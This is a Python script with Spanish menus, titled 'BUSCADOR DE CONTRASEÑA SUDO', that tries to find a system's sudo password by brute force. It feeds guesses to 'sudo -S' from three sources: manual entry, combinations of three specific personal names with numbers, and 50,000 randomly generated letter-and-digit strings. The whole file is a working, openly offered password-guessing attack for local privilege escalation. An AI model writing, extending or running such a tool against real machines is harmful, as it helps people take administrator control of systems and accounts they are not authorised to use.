import subprocess
import random

# ================================================================
# CLASE 1: AdministradorSistema
# ================================================================
class AdministradorSistema:
    def actualizar_paquetes(self):
        subprocess.run(["sudo", "apt", "update"])
    
    def actualizar_numero(self, max):
        return list(range(1, max + 1))

# ================================================================
# CLASE 2: AdministradorClave
# ================================================================
class AdministradorClave:
    def actualizar_paquetes_2(self, num):
        return "jose" + str(num)
    
    def probar_contrasena(self, contrasena):
        try:
            resultado = subprocess.run(
                ["sudo", "-S", "echo", "ok"],
                input=contrasena.encode(),
                capture_output=True,
                timeout=2
            )
            return resultado.returncode == 0
        except:
            return False

# ================================================================
# FUNCION 1: Generar letras aleatorias
# ================================================================
def generar_letras():
    abecedario = ['a','b','c','d','e','f','g','h','i','j','k','l','m','n','o','p','q','r','s','t','u','v','w','x','y','z']
    letras = ""
    for i in range(6):
        letra = random.choice(abecedario)
        letras = letras + letra
    return letras

# ================================================================
# FUNCION 2: Generar numeros
# ================================================================
def generar_numeros():
    numero = random.randint(0, 99)
    return f"{numero:02d}"

# ================================================================
# FUNCION 3: Generar contraseñas aleatorias (limitadas)
# ================================================================
def generar_todas_las_contrasenas():
    abecedario = ['a','b','c','d','e','f','g','h','i','j','k','l','m','n','o','p','q','r','s','t','u','v','w','x','y','z']
    numeros_2_digitos = [f"{i:02d}" for i in range(100)]
    todas = []
    
    for _ in range(50000):
        letras = ""
        for _ in range(6):
            letras = letras + random.choice(abecedario)
        num = random.choice(numeros_2_digitos)
        contrasena = letras + num
        todas.append(contrasena)
    
    nombres = ["jose", "mattagoy", "sanca"]
    for nombre in nombres:
        for num in range(100):
            todas.append(f"{nombre}{num}")
            todas.append(f"{nombre}{num:02d}")
    
    random.shuffle(todas)
    print(f"Generadas {len(todas):,} contraseñas en total.")
    return todas

# ================================================================
# PROGRAMA PRINCIPAL
# ================================================================

print("=" * 50)
print("BUSCADOR DE CONTRASEÑA SUDO")
print("=" * 50)

admin = AdministradorSistema()
admin_clave = AdministradorClave()

cont = 0

while True:
    print("\n" + "=" * 30)
    print(" MENU PRINCIPAL")
    print("=" * 30)
    print("1. Probar contraseñas una por una")
    print("2. Generar contraseñas aleatorias")
    print("3. Probar TODAS las combinaciones (FUERZA BRUTA)")
    print("4. Salir")
    print("=" * 30)
    
    op = input("Elegi una opcion: ")
    
    if op == "1":
        print("Seleccionaste OPCION 1")
        
        while True:
            contrasena = input("Ingresa la contraseña o 'salir': ")
            
            if contrasena.lower() == "salir":
                break
            
            print(f"Probando: {contrasena}")
            
            if admin_clave.probar_contrasena(contrasena):
                print(f"CONTRASEÑA CORRECTA! - {contrasena}")
                break
            else:
                print(f"Contraseña incorrecta: {contrasena}")
                cont += 1
                print(f"Intentos fallidos: {cont}")
                
                if cont >= 3:
                    print("3 intentos fallidos! El sistema puede bloquearse.")
                    seguir = input("Queres seguir intentando? (s/n): ")
                    if seguir.lower() != "s":
                        break
                    cont = 0
    
    elif op == "2":
        print("Seleccionaste OPCION 2")
        
        for i in range(5):
            letras = generar_letras()
            numeros = generar_numeros()
            contrasena = letras + numeros
            print(f"{i+1}. Contraseña generada: {contrasena}")
        
        print("Usa la OPCION 1 para probar estas contraseñas.")
    
    elif op == "3":
        print("Seleccionaste OPCION 3")
        
        confirmar = input("Estas seguro? (s/n): ")
        
        if confirmar.lower() == "s":
            print("Probando combinaciones con nombres primero...")
            
            nombres = ["jose", "mattagoy", "sanca"]
            encontrada = False
            
            for nombre in nombres:
                for num in range(100):
                    contrasena = f"{nombre}{num}"
                    print(f"Probando: {contrasena}")
                    
                    if admin_clave.probar_contrasena(contrasena):
                        print(f"CONTRASEÑA ENCONTRADA! - {contrasena}")
                        encontrada = True
                        break
                    
                    contrasena = f"{nombre}{num:02d}"
                    print(f"Probando: {contrasena}")
                    
                    if admin_clave.probar_contrasena(contrasena):
                        print(f"CONTRASEÑA ENCONTRADA! - {contrasena}")
                        encontrada = True
                        break
                
                if encontrada:
                    break
            
            if not encontrada:
                print("No se encontro con nombres. Probando combinaciones aleatorias...")
                todas = generar_todas_las_contrasenas()
                
                for contrasena in todas:
                    if admin_clave.probar_contrasena(contrasena):
                        print(f"CONTRASEÑA ENCONTRADA! - {contrasena}")
                        encontrada = True
                        break
            
            if not encontrada:
                print("No se encontro la contraseña.")
        else:
            print("Cancelado.")
    
    elif op == "4":
        print("Hasta luego!")
        break
    
    else:
        print("Opcion invalida.")

print("=" * 50)
print("FIN")
print("=" * 50)